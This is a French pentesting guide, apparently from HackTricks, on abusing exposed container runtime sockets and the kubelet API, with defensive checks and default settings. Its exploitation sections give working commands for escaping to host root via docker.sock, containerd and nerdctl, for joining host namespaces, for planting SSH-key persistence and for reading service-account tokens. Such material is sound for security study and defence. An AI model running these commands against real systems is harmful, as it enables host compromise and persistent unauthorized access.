# <span class="translation-source-anchor" id="runtime-api-and-daemon-exposure"></span>Exposition de l’API d’exécution et des démons

{{#include ../../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="overview"></span>Présentation

De nombreuses compromissions réelles de conteneurs ne commencent pas du tout par une évasion d’espace de noms. Elles commencent par un accès au plan de contrôle de l’environnement d’exécution. Si une charge de travail peut communiquer avec `dockerd`, `containerd`, CRI-O, Podman ou kubelet via un socket Unix monté ou un écouteur TCP exposé, l’attaquant peut être en mesure de demander un nouveau conteneur doté de privilèges supérieurs, de monter le système de fichiers de l’hôte, de rejoindre les espaces de noms de l’hôte ou de récupérer des informations sensibles sur le nœud. Dans ces cas, l’API d’exécution constitue la véritable frontière de sécurité, et sa compromission équivaut pratiquement à compromettre l’hôte.

C’est pourquoi l’exposition des sockets d’exécution doit être documentée séparément des protections du noyau. Un conteneur bénéficiant d’un profil seccomp ordinaire, de capacités et d’un confinement MAC peut tout de même n’être qu’à un appel d’API d’une compromission de l’hôte si `/var/run/docker.sock` ou `/run/containerd/containerd.sock` est monté à l’intérieur. L’isolation du noyau du conteneur actuel peut fonctionner exactement comme prévu, tandis que le plan de gestion de l’environnement d’exécution reste entièrement exposé.

## <span class="translation-source-anchor" id="daemon-access-models"></span>Modèles d’accès aux démons

Docker Engine expose traditionnellement son API privilégiée via le socket Unix local `unix:///var/run/docker.sock`. Historiquement, elle a également été exposée à distance par des écouteurs TCP tels que `tcp://0.0.0.0:2375` ou un écouteur protégé par TLS sur le port `2376`. Exposer le démon à distance sans TLS robuste ni authentification des clients revient à transformer l’API Docker en une interface root à distance.

containerd, CRI-O, Podman et kubelet exposent des surfaces similaires à fort impact. Les noms et les procédures diffèrent, mais pas la logique. Si l’interface permet à l’appelant de créer des charges de travail, de monter des chemins de l’hôte, de récupérer des identifiants ou de modifier des conteneurs en cours d’exécution, il s’agit d’un canal de gestion privilégié qui doit être traité comme tel.

Une interface Web de gestion des conteneurs peut exposer la même frontière sans accorder au compte local un accès direct au socket. Par exemple, [le problème Portainer nº 493](https://github.com/portainer/portainer/issues/493) documentait une réinitialisation non authentifiée du mot de passe administrateur dans une ancienne version 1.11.1. Considérez une interface utilisateur accessible localement uniquement comme une piste à examiner : vérifiez la version installée et le comportement d’authentification, le contrôle réel de l’administrateur et la possibilité pour son point de terminaison géré de créer des conteneurs avec un montage lié inscriptible de l’hôte. [La documentation de Portainer](https://docs.portainer.io/admin/environments/add/docker/socket) précise que la gestion reposant sur un socket nécessite l’accès au socket Docker ; un point de terminaison sans privilèges root ou soumis à des restrictions réduit l’impact sur l’hôte. Ne déduisez pas l’existence d’une faille d’authentification ni d’un accès root à l’hôte à partir du seul nom d’un processus, d’un port ou d’une chaîne de version.

Voici des chemins locaux courants à vérifier :

```text
/var/run/docker.sock
/run/docker.sock
/run/containerd/containerd.sock
/var/run/crio/crio.sock
/run/podman/podman.sock
/var/run/kubelet.sock
/run/buildkit/buildkitd.sock
/run/firecracker-containerd.sock
```

Les piles plus anciennes ou plus spécialisées peuvent également exposer des points de terminaison tels que `dockershim.sock`, `frakti.sock` ou `rktlet.sock`. Ils sont moins courants dans les environnements modernes, mais doivent être traités avec la même prudence lorsqu’on les rencontre, car ils représentent des surfaces de contrôle de l’environnement d’exécution plutôt que de simples sockets d’application.

### <span class="translation-source-anchor" id="validate-equivalent-docker-api-mount-forms-at-the-management-proxy"></span>Validez les formes équivalentes de montage de l’API Docker au niveau du proxy de gestion

Une interface de gestion peut autoriser la création de conteneurs tout en interdisant les montages de répertoires de l’hôte. Les chaînes `HostConfig.Binds` comme les objets `HostConfig.Mounts` peuvent demander des montages de répertoires via l’API Docker. Un proxy de Portainer pour la création de conteneurs vérifiait `Binds`, mais ne prenait pas en compte les entrées `Mounts` avec `Type: "bind"`. Un utilisateur authentifié non administrateur disposant des droits de création de conteneurs pouvait utiliser le champ alternatif malgré la restriction sur les montages de répertoires.<sup>[[3]](#references)[[4]](#references)</sup> Le fragment pertinent du corps de la requête est :<sup>[[3]](#references)</sup>

```json
{
  "HostConfig": {
    "Mounts": [{"Type": "bind", "Source": "/host/path", "Target": "/mnt/host"}]
  }
}
```

Si le proxy concerné accepte la requête, le démon monte la source avec ses propres privilèges ; un montage en lecture-écriture peut exposer les fichiers de l’hôte au conteneur. Il s’agit d’une faille d’autorisation du proxy, et non d’un accès non authentifié au démon Docker. Testez les deux formes d’API lors de l’évaluation de la restriction du proxy sur les montages de répertoires.<sup>[[3]](#references)</sup>

## <span class="translation-source-anchor" id="secure-remote-access"></span>Accès distant sécurisé

Si un démon doit être exposé au-delà du socket local, la connexion doit être protégée par TLS et, de préférence, par une authentification mutuelle afin que le démon vérifie le client et que le client vérifie le démon. L’ancienne pratique consistant à exposer le démon Docker en HTTP non chiffré par commodité est l’une des erreurs les plus dangereuses en administration de conteneurs, car la surface d’API permet de créer directement des conteneurs privilégiés.

La configuration Docker historique ressemblait à ceci :

```bash
DOCKER_OPTS="-H unix:///var/run/docker.sock -H tcp://192.168.56.101:2376"
sudo service docker restart
```

Sur les hôtes utilisant systemd, la communication avec le démon peut aussi apparaître sous la forme `fd://`, ce qui signifie que le processus hérite d’un socket déjà ouvert par systemd au lieu de l’ouvrir lui-même. La leçon essentielle ne porte pas sur la syntaxe exacte, mais sur les conséquences en matière de sécurité. Dès que le démon écoute au-delà d’un socket local dont les permissions sont strictement contrôlées, la sécurité du transport et l’authentification du client deviennent obligatoires, et non plus de simples mesures de renforcement facultatives.

## <span class="translation-source-anchor" id="abuse"></span>Exploitation

Si un socket d’exécution est présent, vérifiez de quel socket il s’agit, s’il existe un client compatible et si un accès HTTP brut ou gRPC est possible :

```bash
find / -maxdepth 3 \( -name docker.sock -o -name containerd.sock -o -name crio.sock -o -name podman.sock -o -name kubelet.sock \) 2>/dev/null
ss -xl | grep -E 'docker|containerd|crio|podman|kubelet' 2>/dev/null
docker -H unix:///var/run/docker.sock version 2>/dev/null
podman --url unix:///run/podman/podman.sock info 2>/dev/null
nerdctl --address /run/containerd/containerd.sock --namespace k8s.io ps 2>/dev/null
ctr --address /run/containerd/containerd.sock images ls 2>/dev/null
crictl --runtime-endpoint unix:///run/containerd/containerd.sock ps 2>/dev/null
crictl --runtime-endpoint unix:///var/run/crio/crio.sock ps 2>/dev/null
buildctl --addr unix:///run/buildkit/buildkitd.sock debug workers 2>/dev/null
```

Ces commandes sont utiles, car elles permettent de distinguer un chemin inexistant, un socket monté mais inaccessible et une API privilégiée opérationnelle. Si le client fonctionne, il faut ensuite déterminer si l’API peut lancer un nouveau conteneur avec un montage de répertoire de l’hôte ou le partage de son espace de noms.

### <span class="translation-source-anchor" id="when-no-client-is-installed"></span>Quand aucun client n’est installé

L’absence de `docker`, de `podman` ou d’un autre outil en ligne de commande convivial ne signifie pas que le socket est sûr. Docker Engine utilise HTTP sur son socket Unix, et Podman expose à la fois une API compatible avec Docker et une API native Libpod via `podman system service`. Cela signifie qu’un environnement minimal ne disposant que de `curl` peut tout de même suffire à piloter le démon :

```bash
curl --unix-socket /var/run/docker.sock http://localhost/_ping
curl --unix-socket /var/run/docker.sock http://localhost/v1.54/images/json
curl --unix-socket /var/run/docker.sock \
  -H 'Content-Type: application/json' \
  -d '{"Image":"ubuntu:24.04","Cmd":["id"],"HostConfig":{"Binds":["/:/host"]}}' \
  -X POST http://localhost/v1.54/containers/create

curl --unix-socket /run/podman/podman.sock http://d/_ping
curl --unix-socket /run/podman/podman.sock http://d/v1.40.0/images/json
```

Pour l’exécution de code PHP limitée par `open_basedir`, [les connexions par socket Unix constituent une autre voie](../../../network-services-pentesting/pentesting-web/php-tricks-esp/php-useful-functions-disable_functions-open_basedir-bypass/#unix-sockets-outside-open_basedir) lorsque le processus PHP dispose des permissions système nécessaires pour s’y connecter.

C’est important lors d’une post-exploitation, car les défenseurs suppriment parfois les binaires clients habituels tout en laissant le socket de gestion monté. Sur les hôtes Podman, gardez à l’esprit que le chemin intéressant diffère selon que le déploiement est rootful ou rootless : `unix:///run/podman/podman.sock` pour les instances de service rootful et `unix://$XDG_RUNTIME_DIR/podman/podman.sock` pour celles en mode rootless.

### <span class="translation-source-anchor" id="full-example-docker-socket-to-host-root"></span>Exemple complet : du socket Docker à l’accès root sur l’hôte

Si `docker.sock` est accessible, l’évasion classique consiste à démarrer un nouveau conteneur qui monte le système de fichiers racine de l’hôte, puis à y effectuer un `chroot` :

```bash
docker -H unix:///var/run/docker.sock images
docker -H unix:///var/run/docker.sock run --rm -it -v /:/host ubuntu:24.04 chroot /host /bin/bash
```

Cela permet d’exécuter directement des commandes avec les privilèges root sur l’hôte via le démon Docker. L’impact ne se limite pas à la lecture de fichiers. Une fois dans le nouveau conteneur, l’attaquant peut modifier des fichiers de l’hôte, récupérer des identifiants, installer un mécanisme de persistance ou démarrer d’autres charges de travail privilégiées.

### <span class="translation-source-anchor" id="full-example-docker-socket-to-host-namespaces"></span>Exemple complet : du socket Docker aux espaces de noms de l’hôte

Si l’attaquant préfère rejoindre les espaces de noms plutôt que de se limiter à l’accès au système de fichiers :

```bash
docker -H unix:///var/run/docker.sock run --rm -it --pid=host --privileged ubuntu:24.04 bash
nsenter --target 1 --mount --uts --ipc --net --pid -- bash
```

Cette méthode permet d’accéder à l’hôte en demandant au moteur d’exécution de créer un nouveau conteneur exposant explicitement les espaces de noms de l’hôte, plutôt qu’en exploitant le conteneur existant.

### <span class="translation-source-anchor" id="docker-socket-persistence-pattern"></span>Schéma de persistance via le socket Docker

Le contrôle du moteur d’exécution peut également servir à établir une persistance plutôt qu’à lancer un shell ponctuel. Le schéma général consiste à créer un conteneur auxiliaire avec un montage de l’hôte, à écrire des éléments d’accès autorisés ou un script de démarrage dans le système de fichiers monté de l’hôte, puis à vérifier que l’hôte les prend en compte.

Exemple de structure :

```bash
docker -H unix:///var/run/docker.sock run -d --name helper -v /:/host ubuntu:24.04 sleep infinity
docker -H unix:///var/run/docker.sock exec helper sh -c 'mkdir -p /host/root/.ssh && chmod 700 /host/root/.ssh'
docker -H unix:///var/run/docker.sock cp ./id_ed25519.pub helper:/tmp/key.pub
docker -H unix:///var/run/docker.sock exec helper sh -c 'cat /tmp/key.pub >>/host/root/.ssh/authorized_keys'
```

La même méthode peut cibler des unités systemd, des fragments cron, des fichiers de démarrage d’applications ou des clés SSH, selon ce que l’opérateur souhaite démontrer. L’important est que la modification persistante passe par les droits du démon du moteur d’exécution sur le système de fichiers de l’hôte, et non par des privilèges supplémentaires dans le conteneur d’origine.

### <span class="translation-source-anchor" id="raw-docker-api-helper-pivot"></span>Pivot via l’API Docker brute

Lorsque l’interface en ligne de commande Docker est absente, le même processus de création d’un conteneur auxiliaire avec montage de l’hôte peut être piloté par HTTP via le socket Unix. Le processus général consiste à vérifier l’API, créer un conteneur auxiliaire avec un montage bind de l’hôte, le démarrer, créer une instance exec, puis démarrer cette instance.

```bash
curl --unix-socket /var/run/docker.sock http://localhost/_ping
curl --unix-socket /var/run/docker.sock \
  -H 'Content-Type: application/json' \
  -d '{"Image":"ubuntu:24.04","Cmd":["sleep","3600"],"HostConfig":{"Binds":["/:/host:rw"]}}' \
  -X POST http://localhost/v1.54/containers/create?name=helper
curl --unix-socket /var/run/docker.sock -X POST http://localhost/v1.54/containers/helper/start
curl --unix-socket /var/run/docker.sock \
  -H 'Content-Type: application/json' \
  -d '{"AttachStdout":true,"AttachStderr":true,"Cmd":["chroot","/host","id"]}' \
  -X POST http://localhost/v1.54/containers/helper/exec
```

La requête finale `/exec/<id>/start` dépend de l’ID exec renvoyé, mais le principe de sécurité ne dépend pas de la structure JSON exacte : un accès brut à l’API d’un démon Docker exécuté avec les privilèges root suffit pour demander une charge de travail auxiliaire plus puissante.

### <span class="translation-source-anchor" id="full-example-containerd-socket"></span>Exemple complet : socket containerd

Un socket `containerd` monté est généralement tout aussi dangereux :<sup>[[1]](#references)</sup>

```bash
ctr --address /run/containerd/containerd.sock images pull docker.io/library/busybox:latest
ctr --address /run/containerd/containerd.sock run --tty --privileged --mount type=bind,src=/,dst=/host,options=rbind:rw docker.io/library/busybox:latest host /bin/sh
chroot /host /bin/sh
```

Si un client plus proche de Docker est présent, `nerdctl` peut être plus pratique que `ctr`, car il propose des options familières comme `--privileged`, `--pid=host` et `-v` :

```bash
nerdctl --address /run/containerd/containerd.sock --namespace k8s.io run --rm -it \
  --privileged --pid=host -v /:/host docker.io/library/alpine:latest sh
chroot /host /bin/sh
```

L’impact est là encore la compromission de l’hôte. Même en l’absence d’outils spécifiques à Docker, une autre API de moteur d’exécution peut offrir les mêmes pouvoirs d’administration. Sur les nœuds Kubernetes, `crictl` peut également suffire à la reconnaissance et à l’interaction avec les conteneurs, car il communique directement avec le point de terminaison CRI.

### <span class="translation-source-anchor" id="buildkit-socket"></span>Socket BuildKit

`buildkitd` passe facilement inaperçu, car on le considère souvent comme « simplement le moteur de compilation », mais le démon reste un plan de contrôle privilégié. Un socket `buildkitd.sock` accessible peut permettre à un attaquant d’exécuter des étapes de compilation arbitraires, d’inspecter les capacités des nœuds de travail, d’utiliser des contextes locaux de l’environnement compromis, et de demander des autorisations dangereuses telles que `network.host` ou `security.insecure`, si la configuration du démon les autorise.

Voici des premières interactions utiles :

```bash
buildctl --addr unix:///run/buildkit/buildkitd.sock debug workers
buildctl --addr unix:///run/buildkit/buildkitd.sock du
```

Si le démon accepte les requêtes de compilation, vérifiez si des autorisations non sécurisées sont disponibles :

```bash
buildctl --addr unix:///run/buildkit/buildkitd.sock build \
  --frontend dockerfile.v0 \
  --local context=. \
  --local dockerfile=. \
  --allow network.host \
  --allow security.insecure \
  --output type=local,dest=/tmp/buildkit-out
```

L’impact exact dépend de la configuration du démon, mais un service BuildKit exécuté avec les privilèges root et des autorisations permissives n’est pas une simple commodité anodine pour les développeurs. Considérez-le comme une autre surface d’administration de grande valeur, en particulier sur les exécuteurs CI et les nœuds de compilation partagés.

### <span class="translation-source-anchor" id="kubelet-api-over-tcp"></span>API Kubelet sur TCP

Le kubelet n’est pas un moteur d’exécution de conteneurs, mais il fait tout de même partie du plan de gestion des nœuds et entre souvent dans la réflexion sur les limites de confiance. Si le port sécurisé du kubelet `10250` est accessible depuis la charge de travail, ou si des identifiants de nœud, des kubeconfigs ou des droits de proxy sont exposés, l’attaquant peut énumérer les Pods, récupérer les journaux, ou exécuter des commandes dans des conteneurs locaux au nœud sans jamais passer par le chemin d’admission du serveur d’API Kubernetes.

Commencez par une reconnaissance peu coûteuse :

```bash
curl -sk https://127.0.0.1:10250/pods
curl -sk https://127.0.0.1:10250/runningpods/
TOKEN=$(cat /var/run/secrets/kubernetes.io/serviceaccount/token 2>/dev/null)
curl -sk -H "Authorization: Bearer $TOKEN" https://127.0.0.1:10250/pods
```

Si le kubelet ou le chemin proxy du serveur d’API autorise `exec`, un client compatible avec WebSocket peut permettre l’exécution de code dans d’autres conteneurs du nœud. C’est aussi pourquoi `nodes/proxy` avec uniquement l’autorisation `get` est plus dangereux qu’il n’y paraît : la requête peut tout de même atteindre des points de terminaison du kubelet qui exécutent des commandes, et ces interactions directes avec le kubelet n’apparaissent pas dans les journaux d’audit Kubernetes habituels.<sup>[[2]](#references)</sup>

## <span class="translation-source-anchor" id="checks"></span>Vérifications

L’objectif de ces vérifications est de déterminer si le conteneur peut accéder à un plan de gestion qui aurait dû rester en dehors de la limite de confiance.

```bash
mount | grep -E '/var/run|/run|docker.sock|containerd.sock|crio.sock|podman.sock|kubelet.sock'
ss -lntp 2>/dev/null | grep -E ':2375|:2376'
env | grep -E 'DOCKER_HOST|CONTAINERD_ADDRESS|CRI_CONFIG_FILE|BUILDKIT_HOST|XDG_RUNTIME_DIR'
find /run /var/run -maxdepth 3 \( -name 'buildkitd.sock' -o -name 'podman.sock' \) 2>/dev/null
```

Voici les éléments intéressants :

- Un socket d’exécution monté constitue généralement un accès administratif direct plutôt qu’une simple divulgation d’informations.
- Un port TCP à l’écoute sur `2375` sans TLS doit être considéré comme une situation de compromission à distance.
- Des variables d’environnement telles que `DOCKER_HOST` révèlent souvent que la charge de travail a été conçue intentionnellement pour communiquer avec le moteur d’exécution de l’hôte.

## <span class="translation-source-anchor" id="runtime-defaults"></span>Valeurs par défaut des runtimes

| Runtime / plateforme | État par défaut | Comportement par défaut | Affaiblissement manuel courant |
| --- | --- | --- | --- |
| Moteur Docker | Socket Unix local par défaut | `dockerd` écoute sur le socket local et le démon fonctionne généralement avec les privilèges root | montage de `/var/run/docker.sock`, exposition de `tcp://...:2375`, TLS faible ou absent sur `2376` |
| Podman | Interface en ligne de commande sans démon par défaut | Aucun démon privilégié persistant n’est requis pour une utilisation locale ordinaire ; des sockets API peuvent néanmoins être exposés lorsque `podman system service` est activé | exposition de `podman.sock`, exécution du service à grande échelle, utilisation de l’API en mode root |
| containerd | Socket local privilégié | API d’administration exposée via le socket local et généralement utilisée par des outils de niveau supérieur | montage de `containerd.sock`, accès étendu à `ctr` ou `nerdctl`, exposition d’espaces de noms privilégiés |
| CRI-O | Socket local privilégié | Le point de terminaison CRI est destiné aux composants de confiance locaux au nœud | montage de `crio.sock`, exposition du point de terminaison CRI à des charges de travail non fiables |
| kubelet Kubernetes | API de gestion locale au nœud | Le kubelet ne doit pas être largement accessible depuis les Pods ; l’accès peut exposer l’état des pods, les identifiants et les fonctionnalités d’exécution, selon l’authentification et l’autorisation | montage de sockets ou de certificats kubelet, authentification kubelet faible, réseau de l’hôte associé à un point de terminaison kubelet accessible |



## <span class="translation-source-anchor" id="references"></span>Références

- [1] [Exploitation du socket containerd, partie 1](https://thegreycorner.com/2025/02/12/containerd-socket-exploitation-part-1.html)
- [2] [Risques de contournement du serveur d’API Kubernetes](https://kubernetes.io/docs/concepts/security/api-server-bypass-risks/)
- [3] [Avis de sécurité Portainer - Contournement de la restriction des montages liés via HostConfig.Mounts](https://github.com/portainer/portainer/security/advisories/GHSA-7fw3-x4r2-g7wc)
- [4] [Securelist - Sécurité de la virtualisation : cas de rançongiciels ciblant ESXi et Proxmox](https://securelist.com/virtualization-security-esxi-and-proxmox-ransomware-cases/121819)
